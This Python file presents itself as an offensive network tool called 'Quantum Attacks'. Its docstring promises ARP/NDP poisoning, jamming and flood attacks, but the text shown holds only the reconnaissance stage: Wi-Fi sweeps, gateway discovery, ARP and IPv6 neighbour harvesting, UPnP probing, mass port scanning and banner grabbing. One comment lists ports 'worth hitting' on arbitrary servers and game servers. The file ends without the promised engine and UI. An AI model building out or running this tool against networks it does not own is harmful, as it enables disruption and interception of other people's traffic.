#!/usr/bin/env python3
"""
Quantum Attacks — single-file console edition.

  python QuantumAttacks.py
  python QuantumAttacks.py --demo
  python QuantumAttacks.py --help

Contains: recon (network auto-detect, deep Wi-Fi scan, deep LAN/device scan),
engine (ARP/NDP poison, jam, floods, restore), and the terminal UI.
"""
import os
import re
import sys
import time
import json
import math
import ctypes
import shutil
import socket
import pathlib
import random
import ipaddress
import threading
import subprocess
import concurrent.futures
import select
import ssl
import string
from urllib.parse import urlsplit

HERE = pathlib.Path(__file__).resolve().parent
LOG = HERE / "qa_engine.log"
STATE = HERE / "qa_status.json"

IS_WIN = os.name == "nt"
IS_MAC = sys.platform == "darwin"

try:
    sys.stdout.reconfigure(encoding="utf-8", errors="replace")
except Exception:
    pass

from scapy.all import (
    conf, get_if_hwaddr, sendp, srp, srp1,
    Ether, ARP, IP, UDP, TCP, ICMP, Raw, BOOTP, DHCP,
    IPv6, ICMPv6ND_NA, ICMPv6ND_RA, ICMPv6NDOptDstLLAddr, ICMPv6EchoRequest,
)


# ═════════════════════════════════════════════════════════════════════════════
#  RECON
# ═════════════════════════════════════════════════════════════════════════════
class _GUID(ctypes.Structure):
    _fields_ = [("Data1", ctypes.c_uint32), ("Data2", ctypes.c_uint16),
                ("Data3", ctypes.c_uint16), ("Data4", ctypes.c_ubyte * 8)]


class _SSID(ctypes.Structure):
    _fields_ = [("uSSIDLength", ctypes.c_uint32), ("ucSSID", ctypes.c_ubyte * 32)]


class _IFACE_INFO(ctypes.Structure):
    _fields_ = [("InterfaceGuid", _GUID),
                ("strInterfaceDescription", ctypes.c_wchar * 256),
                ("isState", ctypes.c_uint32)]


class _IFACE_LIST(ctypes.Structure):
    _fields_ = [("dwNumberOfItems", ctypes.c_uint32),
                ("dwIndex", ctypes.c_uint32),
                ("InterfaceInfo", _IFACE_INFO * 1)]


def _wlan_trigger_scan():
    """Ask the radio for a fresh sweep (WlanScan / nmcli rescan); ignore errors."""
    if not IS_WIN:
        if not IS_MAC:
            try:
                subprocess.run(["nmcli", "dev", "wifi", "rescan"],
                               capture_output=True, timeout=6)
            except Exception:
                pass
        return
    try:
        wlan = ctypes.windll.wlanapi
    except Exception:
        return
    handle = ctypes.c_void_p()
    neg = ctypes.c_uint32()
    if wlan.WlanOpenHandle(2, None, ctypes.byref(neg), ctypes.byref(handle)) != 0:
        return
    try:
        plist = ctypes.POINTER(_IFACE_LIST)()
        if wlan.WlanEnumInterfaces(handle, None, ctypes.byref(plist)) != 0:
            return
        if plist.contents.dwNumberOfItems < 1:
            return
        guid = plist.contents.InterfaceInfo[0].InterfaceGuid
        wlan.WlanScan(handle, ctypes.byref(guid), None, None, None)
    except Exception:
        pass
    finally:
        try:
            wlan.WlanCloseHandle(handle, None)
        except Exception:
            pass


def _parse_wifi_deep(out):
    """Parse `netsh wlan show networks mode=bssid` into rich per-SSID dicts."""
    res = {}
    cur = None
    bss = None
    for line in out.splitlines():
        m = re.match(r"^\s*SSID\s+\d+\s*:\s*(.*)$", line)
        if m:
            name = m.group(1).strip()
            key = name if name else "(Hidden Network)"
            cur = res.setdefault(key, {
                "name": key, "hidden": not bool(name), "signal": 0,
                "auth": "", "encryption": "", "bssids": [],
            })
            bss = None
            continue
        if cur is None:
            continue
        m = re.match(r"^\s*Authentication\s*:\s*(.*)$", line)
        if m:
            cur["auth"] = m.group(1).strip()
            continue
        m = re.match(r"^\s*Encryption\s*:\s*(.*)$", line)
        if m:
            cur["encryption"] = m.group(1).strip()
            continue
        m = re.match(r"^\s*BSSID\s+\d+\s*:\s*([0-9a-fA-F:]{17})", line)
        if m:
            bss = {"bssid": m.group(1).lower(), "signal": 0, "band": "",
                   "channel": None, "radio": ""}
            cur["bssids"].append(bss)
            continue
        if bss is not None:
            m = re.match(r"^\s*Signal\s*:\s*(\d+)%", line)
            if m:
                bss["signal"] = int(m.group(1))
                cur["signal"] = max(cur["signal"], bss["signal"])
                continue
            m = re.match(r"^\s*Radio type\s*:\s*(.*)$", line)
            if m:
                bss["radio"] = m.group(1).strip()
                continue
            m = re.match(r"^\s*Band\s*:\s*(.*)$", line)
            if m:
                bss["band"] = m.group(1).strip()
                continue
            m = re.match(r"^\s*Channel\s*:\s*(\d+)", line)
            if m:
                bss["channel"] = int(m.group(1))
                continue
    for v in res.values():
        a = str(v.get("auth", ""))
        if a.endswith("-Personal"):
            v["auth"] = a.replace("-Personal", "")
        v["bssids"].sort(key=lambda b: -b["signal"])
    return res


def _merge_wifi(into, other):
    for k, v in other.items():
        if k not in into:
            into[k] = v
            continue
        tgt = into[k]
        tgt["signal"] = max(tgt["signal"], v["signal"])
        if not tgt["auth"] and v["auth"]:
            tgt["auth"] = v["auth"]
        if not tgt["encryption"] and v["encryption"]:
            tgt["encryption"] = v["encryption"]
        seen = {b["bssid"]: b for b in tgt["bssids"]}
        for b in v["bssids"]:
            if b["bssid"] in seen:
                if b["signal"] > seen[b["bssid"]]["signal"]:
                    seen[b["bssid"]].update(b)
            else:
                tgt["bssids"].append(b)
        tgt["bssids"].sort(key=lambda b: -b["signal"])
    return into


_MAC_AIRPORT = ("/System/Library/PrivateFrameworks/Apple80211.framework/"
                "Versions/Current/Resources/airport")


def _mac_airport(*args, timeout=12):
    """Run macOS `airport` (not in PATH by default - try the full path too)."""
    for cmd in (["airport"] + list(args), [_MAC_AIRPORT] + list(args)):
        try:
            out = subprocess.run(cmd, capture_output=True, text=True,
                                 timeout=timeout, errors="ignore")
            if out.stdout:
                return out.stdout
        except Exception:
            continue
    return ""


def _band_from_freq(freq):
    try:
        f = float(freq)
    except Exception:
        return ""
    if f < 3000:
        return "2.4 GHz"
    if f < 5900:
        return "5 GHz"
    return "6 GHz"


def _chan_from_freq(freq):
    try:
        f = int(float(freq))
    except Exception:
        return None
    if f == 2484:
        return 14
    if f < 3000:
        return (f - 2407) // 5
    if f < 5900:
        return (f - 5000) // 5
    return None


def _parse_nmcli_wifi(out):
    """nmcli -t -f BSSID,SSID,FREQ,SIGNAL,SECURITY,CHAN dev wifi list"""
    res = {}
    for line in out.splitlines():
        line = line.rstrip("\r\n")
        if not line.strip():
            continue
        parts = [p.replace("\\:", ":").replace("\\\\", "\\")
                 for p in re.split(r"(?<!\\):", line)]
        if len(parts) < 6:
            continue
        bssid, ssid, freq, sig, sec, chan = parts[:6]
        if not re.match(r"^[0-9a-fA-F:]{17}$", bssid):
            continue
        name = ssid or "(Hidden Network)"
        try:
            fsig = float(freq.split()[0])
        except Exception:
            fsig = 0
        try:
            chan_n = int(chan)
        except Exception:
            chan_n = _chan_from_freq(fsig)
        try:
            sig_v = int(float(sig))
        except Exception:
            sig_v = 0
        item = res.setdefault(name, {
            "name": name, "hidden": not bool(ssid), "signal": 0,
            "auth": sec, "encryption": "", "bssids": [],
        })
        item["auth"] = item["auth"] or sec
        item["bssids"].append({
            "bssid": bssid.lower(), "signal": sig_v,
            "band": _band_from_freq(fsig), "channel": chan_n, "radio": "",
        })
        item["signal"] = max(item["signal"], sig_v)
    for v in res.values():
        v["bssids"].sort(key=lambda b: -b["signal"])
    return res


def _parse_airport_wifi(out):
    """macOS `airport -s` table."""
    res = {}
    for line in out.splitlines():
        m = re.match(r"^(.*?)\s+([0-9a-fA-F:]{17})\s+(-?\d+)\s+(\d+)", line)
        if not m:
            continue
        name = m.group(1).strip() or "(Hidden Network)"
        bssid = m.group(2).lower()
        rssi = int(m.group(3))
        chan = int(m.group(4))
        tail = line.split()
        sec = tail[-1] if tail else ""
        sig_v = max(0, min(100, 2 * (rssi + 100)))
        band = "2.4 GHz" if chan <= 14 else ("5 GHz" if chan < 177 else "6 GHz")
        item = res.setdefault(name, {
            "name": name, "hidden": name == "(Hidden Network)", "signal": 0,
            "auth": sec, "encryption": "", "bssids": [],
        })
        item["signal"] = max(item["signal"], sig_v)
        item["bssids"].append({
            "bssid": bssid, "signal": sig_v, "band": band,
            "channel": chan, "radio": "",
        })
    return res


def _parse_iwlist_wifi(out):
    """Kali/old-style `iwlist <iface> scan` output."""
    res = {}
    cur = None
    cells = []
    for line in out.splitlines():
        s = line.strip()
        m = re.search(r"Address:\s*([0-9a-fA-F:]{17})", s)
        if s.startswith("Cell ") and m:
            if cur:
                cells.append(cur)
            cur = {"bssid": m.group(1).lower(), "signal": 0, "band": "",
                   "channel": None, "radio": "", "name": "", "auth": ""}
            continue
        if cur is None:
            continue
        if s.startswith("ESSID:"):
            cur["name"] = s.split(":", 1)[1].strip().strip('"')
        elif s.startswith("Channel:"):
            try:
                cur["channel"] = int(s.split(":", 1)[1].strip())
            except Exception:
                pass
        elif s.startswith("Frequency:"):
            fm = re.search(r"([0-9.]+)\s*GHz", s)
            if fm:
                cur["band"] = _band_from_freq(float(fm.group(1)) * 1000)
                if cur["channel"] is None:
                    cur["channel"] = _chan_from_freq(float(fm.group(1)) * 1000)
        elif "Signal level=" in s:
            sm = re.search(r"Signal level[=:]\s*(-?\d+)", s)
            if sm:
                try:
                    cur["signal"] = max(0, min(100, 2 * (int(sm.group(1)) + 100)))
                except Exception:
                    pass
        elif "Encryption key:on" in s:
            cur["auth"] = cur["auth"] or "WPA/WPA2"
        elif "WPA2" in s:
            cur["auth"] = "WPA2"
        elif "WPA3" in s:
            cur["auth"] = "WPA3"
        elif "WEP" in s and not cur["auth"]:
            cur["auth"] = "WEP"
    if cur:
        cells.append(cur)
    for c in cells:
        name = c["name"] or "(Hidden Network)"
        item = res.setdefault(name, {
            "name": name, "hidden": not c["name"], "signal": 0,
            "auth": c["auth"], "encryption": "", "bssids": [],
        })
        item["signal"] = max(item["signal"], c["signal"])
        item["bssids"].append({
            "bssid": c["bssid"], "signal": c["signal"], "band": c["band"],
            "channel": c["channel"], "radio": "",
        })
    for v in res.values():
        v["bssids"].sort(key=lambda b: -b["signal"])
    return res


def _linux_wifi_iface():
    try:
        out = subprocess.run(["iw", "dev"], capture_output=True, text=True,
                             timeout=5, errors="ignore").stdout
        m = re.search(r"Interface\s+(\S+)", out)
        if m:
            return m.group(1)
    except Exception:
        pass
    wifi = connected_wifi()
    return wifi.get("name") or ""


def _netsh_pass():
    if IS_WIN:
        try:
            out = subprocess.run(
                ["netsh", "wlan", "show", "networks", "mode=bssid"],
                capture_output=True, text=True, timeout=15, errors="ignore"
            ).stdout
        except Exception:
            out = ""
        return _parse_wifi_deep(out)
    if IS_MAC:
        return _parse_airport_wifi(_mac_airport("-s", timeout=15))
    try:
        out = subprocess.run(
            ["nmcli", "-t", "-f", "BSSID,SSID,FREQ,SIGNAL,SECURITY,CHAN",
             "dev", "wifi", "list", "--rescan", "no"],
            capture_output=True, text=True, timeout=20, errors="ignore").stdout
        res = _parse_nmcli_wifi(out)
        if res:
            return res
    except Exception:
        pass
    iface = _linux_wifi_iface()
    if iface:
        try:
            out = subprocess.run(["iwlist", iface, "scan"],
                                 capture_output=True, text=True, timeout=15,
                                 errors="ignore").stdout
            return _parse_iwlist_wifi(out)
        except Exception:
            pass
    return {}


def scan_wifi_deep(passes=2, gap=0.9):
    """Fresh radio sweep + rich netsh parse: visible, weak and hidden SSIDs,
    with BSSID, band, channel, radio, auth, encryption and signal."""
    _wlan_trigger_scan()
    time.sleep(2.4)
    merged = {}
    for p in range(passes):
        _merge_wifi(merged, _netsh_pass())
        if p < passes - 1:
            time.sleep(gap)
    items = list(merged.values())
    items.sort(key=lambda x: (-x["signal"], x["name"].lower()))
    return items


def _connected_wifi_posix():
    """Linux (nmcli / iw) and macOS (airport) connected Wi-Fi details."""
    if not IS_MAC:
        try:
            out = subprocess.run(
                ["nmcli", "-t", "-f", "IN-USE,SSID,BSSID,FREQ,SIGNAL,SECURITY,DEVICE",
                 "dev", "wifi", "list", "--rescan", "no"],
                capture_output=True, text=True, timeout=8, errors="ignore").stdout
            for line in out.splitlines():
                parts = [p.replace("\\:", ":") for p in
                         re.split(r"(?<!\\):", line)]
                if len(parts) < 7 or parts[0].strip() not in ("*", "yes"):
                    continue
                _u, ssid, bssid, freq, sig, sec, dev = parts[:7]
                try:
                    fsig = float(freq.split()[0])
                except Exception:
                    fsig = 0
                ch = _chan_from_freq(fsig)
                return {
                    "state": "connected", "ssid": ssid,
                    "bssid": bssid.lower(), "band": _band_from_freq(fsig),
                    "channel": str(ch or ""), "auth": sec, "cipher": "",
                    "signal": sig, "name": dev, "guid": "", "rx": "",
                    "tx": "", "rssi": "",
                }
        except Exception:
            pass
        try:
            iface = _linux_wifi_iface()
            out = subprocess.run(["iw", "dev", iface, "link"],
                                 capture_output=True, text=True, timeout=5,
                                 errors="ignore").stdout
            sm = re.search(r"SSID:\s*(.+)", out)
            if sm:
                return {"state": "connected", "ssid": sm.group(1).strip(),
                        "bssid": "", "band": "", "channel": "", "auth": "",
                        "cipher": "", "signal": "", "name": iface, "guid": "",
                        "rx": "", "tx": "", "rssi": ""}
        except Exception:
            pass
        return {}
    # macOS
    out = _mac_airport("-I", timeout=8)
    kv = {}
    for line in out.splitlines():
        if ":" in line:
            k, v = line.split(":", 1)
            kv[k.strip().lower()] = v.strip()
    if kv.get("state", "").lower() != "running":
        return {}
    name = ""
    try:
        nout = subprocess.run(["networksetup", "-listallhardwareports"],
                              capture_output=True, text=True, timeout=5,
                              errors="ignore").stdout
        m = re.search(r"Wi-Fi[\s\S]{0,80}?Device:\s*(\S+)", nout)
        if m:
            name = m.group(1)
    except Exception:
        pass
    return {
        "state": "connected", "ssid": kv.get("ssid", ""),
        "bssid": kv.get("bssid", "").lower(), "band": "",
        "channel": kv.get("channel", "").split(",")[0], "auth": "",
        "cipher": "", "signal": "", "name": name, "guid": "",
        "rx": "", "tx": "", "rssi": kv.get("agrctlrssi", ""),
    }


def connected_wifi():
    """Details of the currently connected wireless network (incl. adapter name/GUID)."""
    if not IS_WIN:
        return _connected_wifi_posix()
    out = ""
    try:
        out = subprocess.run(["netsh", "wlan", "show", "interfaces"],
                             capture_output=True, text=True, timeout=8,
                             errors="ignore").stdout
    except Exception:
        return {}
    want = {
        "State": "state", "SSID": "ssid", "AP BSSID": "bssid", "Band": "band",
        "Channel": "channel", "Authentication": "auth", "Cipher": "cipher",
        "Radio type": "radio", "Receive rate (Mbps)": "rx", "Transmit rate (Mbps)": "tx",
        "Signal": "signal", "Rssi": "rssi", "GUID": "guid",
    }
    blocks = []
    cur = None
    for line in out.splitlines():
        if ":" not in line:
            continue
        k, v = line.split(":", 1)
        k = k.strip()
        if k == "Name":
            cur = {"name": v.strip()}
            blocks.append(cur)
            continue
        if cur is not None and k in want:
            cur[want[k]] = v.strip()
    info = next((b for b in blocks if b.get("state", "").lower() == "connected"), None)
    if info is None:
        info = blocks[0] if blocks else {}
    if info.get("state", "").lower() != "connected":
        info["ssid"] = ""
    return info


def wifi_route():
    """(iface, myip, gw) of the connected Wi-Fi adapter.

    The system default route is not reliable for local Wi-Fi work: a VPN or
    tunnel adapter (Cloudflare WARP, WireGuard, etc.) can own the route to
    8.8.8.8, and its gateway never answers ARP. This resolves the wireless
    adapter by name/GUID and reads that adapter's own gateway from the route
    table. Returns None when no wireless adapter is connected."""
    wifi = connected_wifi()
    if wifi.get("state", "").lower() != "connected" or not wifi.get("ssid"):
        return None
    name = (wifi.get("name") or "").strip().lower()
    guid = (wifi.get("guid") or "").strip().strip("{}").lower()
    if not name and not guid:
        return None
    iface = None
    myip = ""
    try:
        interfaces = conf.ifaces
    except Exception:
        interfaces = {}
    for key, itf in interfaces.items():
        k = str(key).lower()
        nm = str(getattr(itf, "name", "") or "").strip().lower()
        if (guid and guid in k) or (name and nm == name):
            iface = key
            myip = str(getattr(itf, "ip", "") or "")
            break
    if not iface:
        return None
    gw = ""
    try:
        for dst, msk, g, ifc, addr, metric in conf.route.routes:
            if (dst == 0 and msk == 0 and g and g != "0.0.0.0"
                    and str(ifc).lower() == str(iface).lower()):
                gw = g
                if not myip:
                    myip = str(addr or "")
                break
    except Exception:
        gw = ""
    if not gw:
        return None
    return iface, myip, gw


def _ll_from_mac(mac):
    try:
        b = bytes(int(x, 16) for x in mac.split(":"))
        raw = bytes([b[0] ^ 0x02, b[1], b[2], 0xFF, 0xFE, b[3], b[4], b[5]])
        return "fe80::" + ":".join(raw[i:i + 2].hex() for i in range(0, 8, 2))
    except Exception:
        return None


def _resolve_names(ips, timeout=0.9):
    res = {}

    def worker(ip):
        try:
            res[ip] = socket.gethostbyaddr(ip)[0]
        except Exception:
            pass

    ts = [threading.Thread(target=worker, args=(ip,), daemon=True) for ip in ips]
    for t in ts:
        t.start()
    deadline = time.time() + timeout
    for t in ts:
        t.join(max(0.0, deadline - time.time()))
    return res


def _ipv6_neighbors():
    """MAC (lowercase, colon form) -> list of IPv6 addresses from the neighbour table."""
    out = ""
    if not IS_WIN:
        cmd = ["ndp", "-an"] if IS_MAC else ["ip", "-6", "neigh", "show"]
        try:
            out = subprocess.run(cmd, capture_output=True, text=True,
                                 timeout=8, errors="ignore").stdout
        except Exception:
            return {}
        # Linux: `fe80::... dev wlan0 lladdr aa:bb:.. STALE`   macOS: same shape
        table = {}
        for line in out.splitlines():
            m = re.search(r"([0-9a-fA-F:]+)\s+.*?lladdr\s+([0-9a-fA-F:]{17})", line)
            if not m:
                continue
            addr, mac = m.group(1).lower(), m.group(2).lower()
            if addr.startswith("ff") or addr.startswith("fe80"):
                pass
            lst = table.setdefault(mac, [])
            if addr not in lst:
                lst.append(addr)
        return table
    try:
        out = subprocess.run(["netsh", "interface", "ipv6", "show", "neighbors"],
                             capture_output=True, text=True, timeout=8,
                             errors="ignore").stdout
    except Exception:
        return {}
    table = {}
    for line in out.splitlines():
        parts = line.split()
        if len(parts) < 3:
            continue
        addr, mac = parts[0], parts[1]
        if ":" not in addr or addr.lower().startswith("ff"):
            continue
        mac = mac.lower().replace("-", ":")
        if len(mac) != 17 or mac.count(":") != 5:
            continue
        try:
            int(mac.replace(":", ""), 16)
        except Exception:
            continue
        lst = table.setdefault(mac, [])
        if addr not in lst:
            lst.append(addr)
    return table


_OUI = {
    "b8:27:eb": "Raspberry Pi", "dc:a6:32": "Raspberry Pi",
    "e4:5f:01": "Raspberry Pi", "28:cd:c1": "Raspberry Pi",
    "3c:5a:b4": "Google", "94:10:3e": "Google", "f4:f5:d8": "Google",
    "1c:f2:9a": "Google", "54:60:09": "Google",
    "00:17:88": "Philips Hue", "ec:b5:fa": "Signify", "a4:cf:12": "Signify",
    "ac:63:be": "Amazon", "44:65:0d": "Amazon", "68:37:e9": "Amazon",
    "50:dc:e7": "Amazon", "f0:81:73": "Amazon", "a0:02:dc": "Amazon",
    "00:1b:63": "Apple", "3c:07:54": "Apple", "a4:83:e7": "Apple",
    "f0:18:98": "Apple", "7c:d1:c3": "Apple",
    "00:e0:fc": "Huawei", "48:46:fb": "Huawei", "f4:9f:f3": "Huawei",
    "50:c7:bf": "TP-Link", "38:d5:47": "TP-Link", "b0:be:76": "TP-Link",
    "f4:ec:38": "TP-Link",
}


def mac_vendor(mac):
    if not mac or len(mac) < 8:
        return ""
    try:
        first = int(mac[:2], 16)
    except Exception:
        return ""
    if first & 0x02:
        return "randomised"
    return _OUI.get(mac[:8].lower(), "")


_PORTS = [21, 22, 23, 53, 80, 81, 111, 135, 139, 161, 443, 445, 515, 554,
          631, 1883, 1900, 2049, 3000, 3389, 5000, 5357, 5432, 6379, 7547,
          7681, 8000, 8080, 8081, 8443, 8883, 9100, 62078]

# "Other" target class: every service + game-server port worth hitting when
# the target is an arbitrary IP (server, game server, VPS, any device).
_OTHER_PORTS = (
    21, 22, 23, 25, 53, 80, 110, 123, 143, 443, 445, 465, 587, 993, 995,
    1194, 1433, 1521, 1723, 1883, 2049, 2375, 2456, 3000, 3074, 3306, 3389,
    3478, 3479, 3658, 4379, 4380, 4444, 4500, 5000, 5060, 5061, 5357, 5432,
    5555, 5900, 6379, 6567, 7547, 7777, 7778, 8080, 8081, 8443, 8883, 9000,
    9090, 9200, 10000, 11211, 1701, 19132, 25565, 27015, 27036, 28015,
    28960, 30000, 34197, 51820,
)


def _port_scan_many(ips, ports, timeout=0.4, max_workers=128):
    results = {ip: [] for ip in ips}
    jobs = [(ip, p) for ip in ips for p in ports]
    if not jobs:
        return results

    def probe(job):
        ip, p = job
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(timeout)
        try:
            if s.connect_ex((ip, p)) == 0:
                return ip, p
        except Exception:
            pass
        finally:
            try:
                s.close()
            except Exception:
                pass
        return None

    try:
        with concurrent.futures.ThreadPoolExecutor(
                max_workers=min(max_workers, len(jobs))) as ex:
            for r in ex.map(probe, jobs):
                if r:
                    results[r[0]].append(r[1])
    except Exception:
        pass
    for k in results:
        results[k].sort()
    return results


def _http_get(url, timeout=0.7):
    try:
        host = url.split("//", 1)[1].split("/", 1)[0]
        path = "/" + url.split("//", 1)[1].split("/", 1)[1] if "/" in url.split("//", 1)[1] else "/"
        s = socket.create_connection((host, 80), timeout=timeout)
        s.settimeout(timeout)
        s.sendall(("GET %s HTTP/1.0\r\nHost: %s\r\nConnection: close\r\n\r\n" % (path, host)).encode())
        buf = b""
        while len(buf) < 65536:
            d = s.recv(4096)
            if not d:
                break
            buf += d
        s.close()
        return buf.decode("utf-8", errors="ignore")
    except Exception:
        return ""


def _ssdp_scan(timeout=1.2):
    """Best-effort SSDP/UPnP discovery: ip -> {name, model}."""
    found = {}
    s = None
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.settimeout(0.35)
        msg = (b"M-SEARCH * HTTP/1.1\r\nHOST: 239.255.255.250:1900\r\n"
               b'MAN: "ssdp:discover"\r\nMX: 1\r\nST: ssdp:all\r\n\r\n')
        s.sendto(msg, ("239.255.255.250", 1900))
        end = time.time() + timeout
        seen_loc = set()
        while time.time() < end:
            try:
                data, addr = s.recvfrom(4096)
            except socket.timeout:
                continue
            except Exception:
                break
            ip = addr[0]
            entry = found.setdefault(ip, {"name": "", "model": ""})
            txt = data.decode("utf-8", errors="ignore")
            loc = ""
            for ln in txt.split("\r\n"):
                if ":" in ln:
                    k, v = ln.split(":", 1)
                    kl = k.strip().lower()
                    if kl == "location":
                        loc = v.strip()
                    elif kl == "server" and not entry["name"]:
                        srv = v.strip().split("/")[0].strip()
                        if srv and srv.lower() != "windows":
                            entry["name"] = srv
            if loc.startswith("http") and loc not in seen_loc:
                seen_loc.add(loc)
                xml = _http_get(loc, 0.7)
                m = re.search(r"<friendlyName>(.*?)</friendlyName>", xml)
                if m and m.group(1).strip():
                    entry["name"] = m.group(1).strip()
                m = re.search(r"<modelName>(.*?)</modelName>", xml)
                if m and m.group(1).strip():
                    entry["model"] = m.group(1).strip()
    except Exception:
        pass
    finally:
        if s:
            try:
                s.close()
            except Exception:
                pass
    return found


def _arp_cache():
    """Existing ARP cache entries: ip -> mac (catches hosts that skip the sweep)."""
    res = {}
    if not IS_WIN:
        cmd = ["arp", "-an"] if IS_MAC else ["ip", "neigh", "show"]
        try:
            out = subprocess.run(cmd, capture_output=True, text=True,
                                 timeout=8, errors="ignore").stdout
        except Exception:
            return res
        if IS_MAC:
            for line in out.splitlines():
                m = re.search(r"\((\d{1,3}(?:\.\d{1,3}){3})\)\s+at\s+([0-9a-fA-F:]{17})", line)
                if m:
                    res[m.group(1)] = m.group(2).lower()
            return res
        for line in out.splitlines():
            m = re.search(r"^(\d{1,3}(?:\.\d{1,3}){3})\b.*?\s([0-9a-fA-F]{2}(?::[0-9a-fA-F]{2}){5})", line)
            if m:
                res[m.group(1)] = m.group(2).lower()
        return res
    try:
        out = subprocess.run(["arp", "-a"], capture_output=True, text=True,
                             timeout=8, errors="ignore").stdout
    except Exception:
        return res
    for line in out.splitlines():
        m = re.search(r"(\d{1,3}(?:\.\d{1,3}){3})\s+([0-9a-fA-F]{2}(?:[-:][0-9a-fA-F]{2}){5})", line)
        if m:
            ip = m.group(1)
            mac = m.group(2).lower().replace("-", ":")
            if mac not in ("ff:ff:ff:ff:ff:ff", "00:00:00:00:00:00",
                           "01:00:5e:00:00:00", "33:33:00:00:00:01"):
                res[ip] = mac
    return res


def _is_admin():
    if not IS_WIN:
        try:
            return os.geteuid() == 0
        except Exception:
            return False
    try:
        return bool(ctypes.windll.shell32.IsUserAnAdmin())
    except Exception:
        return False


def _ping_cmd(host, v6=False):
    if IS_WIN:
        return ["ping", "-6" if v6 else "-4", "-n", "1", "-w", "600", host]
    if IS_MAC:
        return ["ping", "-6" if v6 else "-4", "-c", "1", "-W", "1000", host]
    return ["ping", "-6" if v6 else "-4", "-c", "1", "-W", "1", host]


def _gw_mac(iface, gw, tries=2, timeout=1.3):
    """MAC of the gateway: ARP probe with retries, then the OS ARP cache
    (pinging the gateway first so the OS itself resolves and caches it)."""
    for _ in range(tries):
        try:
            ans = srp1(Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=gw),
                       iface=iface, timeout=timeout, verbose=0)
            if ans and ans.hwsrc:
                return ans.hwsrc.lower()
        except Exception:
            break
    mac = _arp_cache().get(str(gw))
    if mac:
        return mac
    try:
        subprocess.run(_ping_cmd(str(gw)),
                       capture_output=True, timeout=4, errors="ignore")
    except Exception:
        pass
    return _arp_cache().get(str(gw))


def _v6_poke():
    """Ping the IPv6 all-nodes multicast so neighbours answer, then refresh table."""
    try:
        subprocess.run(_ping_cmd("ff02::1", v6=True),
                       capture_output=True, timeout=6, errors="ignore")
    except Exception:
        pass
    time.sleep(0.4)
    return _ipv6_neighbors()


def _http_banner(ip, port=80, timeout=0.8):
    """Pull Server header + <title> from a web port (best effort)."""
    s = None
    try:
        s = socket.create_connection((ip, port), timeout=timeout)
        s.settimeout(timeout)
        s.sendall(("HEAD / HTTP/1.0\r\nHost: %s\r\nConnection: close\r\n\r\n" % ip).encode())
        buf = b""
        while len(buf) < 8192:
            d = s.recv(2048)
            if not d:
                break
            buf += d
            if b"\r\n\r\n" in buf:
                break
        txt = buf.decode("utf-8", errors="ignore")
        srv = ""
        for ln in txt.split("\r\n"):
            if ln.lower().startswith("server:"):
                srv = ln.split(":", 1)[1].strip()
                break
        return srv
    except Exception:
        return ""
    finally:
        if s:
            try:
                s.close()
            except Exception:
                pass


_PORT_NAMES = {
    21: "ftp", 22: "ssh", 23: "telnet", 53: "dns", 80: "http", 81: "http",
    111: "rpcbind", 135: "msrpc", 139: "netbios", 161: "snmp", 443: "https",
    445: "smb", 515: "printer", 554: "rtsp", 631: "ipp", 1883: "mqtt",
    1900: "upnp", 2049: "nfs", 3000: "http-dev", 3389: "rdp", 5000: "upnp",
    5357: "wsd", 5432: "postgres", 6379: "redis", 7547: "cwmp", 7681: "ttyd",
    8000: "http-alt", 8080: "http-alt", 8081: "http-alt", 8443: "https-alt",
    8883: "mqtt-tls", 9100: "printer-raw", 62078: "iphone-sync",
}

_RISKY_PORTS = {
    21: "FTP open", 23: "Telnet open", 161: "SNMP exposed", 445: "SMB exposed",
    554: "RTSP camera stream", 1883: "MQTT broker open", 3389: "RDP exposed",
    5432: "PostgreSQL exposed", 6379: "Redis exposed", 7547: "TR-069 admin",
    7681: "ttyd web shell", 9100: "raw printer port",
}


def _tls_banner(ip, port=443, timeout=0.9):
    try:
        ctx = ssl._create_unverified_context()
        raw = socket.create_connection((ip, port), timeout=timeout)
        try:
            with ctx.wrap_socket(raw, server_hostname=None) as ss:
                ss.settimeout(timeout)
                ss.sendall(("HEAD / HTTP/1.0\r\nHost: %s\r\nConnection: close\r\n\r\n" % ip).encode())
                data = ss.recv(2048).decode("utf-8", errors="ignore")
            for ln in data.split("\r\n"):
                if ln.lower().startswith("server:"):
                    return ln.split(":", 1)[1].strip()
        finally:
            try:
                raw.close()
            except Exception:
                pass
    except Exception:
        pass
    return ""


def _tcp_banner(ip, port, timeout=0.6):
    """Short text banner from a plain TCP service (ssh, ftp, smtp, telnet...)."""
    try:
        s = socket.create_connection((ip, port), timeout=timeout)
        s.settimeout(timeout)
        try:
            if port == 6379:
                s.sendall(b"PING\r\n")
            d = s.recv(160)
            return d.decode("utf-8", errors="ignore").strip().replace("\r", " ").replace("\n", " ")[:60]
        finally:
            s.close()
    except Exception:
        return ""


def _identify_services(ip, ports):
    """Ports -> short human strings, e.g. '22 ssh(OpenSSH_9.6)', '80 http(nopenresty)'."""
    out = []
    for p in ports[:14]:
        label = _PORT_NAMES.get(p, "")
        detail = ""
        try:
            if p in (80, 8080, 8000, 8081, 81):
                detail = _http_banner(ip, p) or ""
            elif p in (443, 8443):
                detail = _tls_banner(ip, p) or ""
            elif p in (21, 22, 23, 25, 110, 143, 587):
                detail = _tcp_banner(ip, p) or ""
        except Exception:
            pass
        if label:
            out.append(("%d %s%s" % (p, label, "(" + detail[:28] + ")" if detail else "")))
        else:
            out.append("%d%s" % (p, "(" + detail[:28] + ")" if detail else ""))
    return out


def _device_kind(h):
    """Guess what a LAN host is from name / vendor / model / ports."""
    name = (str(h.get("name") or "") + " " + str(h.get("model") or "")).lower()
    vendor = str(h.get("vendor") or "").lower()
    ports = set(h.get("ports") or [])
    if h.get("label") == "Gateway":
        return "router / gateway"
    if 9100 in ports and 631 in ports:
        return "printer"
    if 554 in ports or "camera" in name:
        return "camera / nvr"
    if 3389 in ports or 445 in ports:
        return "windows pc"
    if 22 in ports and (62078 in ports or "iphone" in name):
        return "mac / linux host"
    if "iphone" in name or "ipad" in name:
        return "apple mobile"
    if "android" in name or "phone" in name:
        return "android phone"
    if "tv" in name or "chromecast" in vendor or "roku" in name:
        return "smart tv / cast"
    if "raspberry" in vendor:
        return "raspberry pi"
    if "amazon" in vendor or "echo" in name:
        return "smart speaker"
    if "google" in vendor:
        return "android / google device"
    if "apple" in vendor:
        return "apple device"
    if ports & {80, 443, 8080, 8443}:
        return "web device"
    if ports & {1883, 1900, 5357, 5000}:
        return "iot device"
    return "lan host"


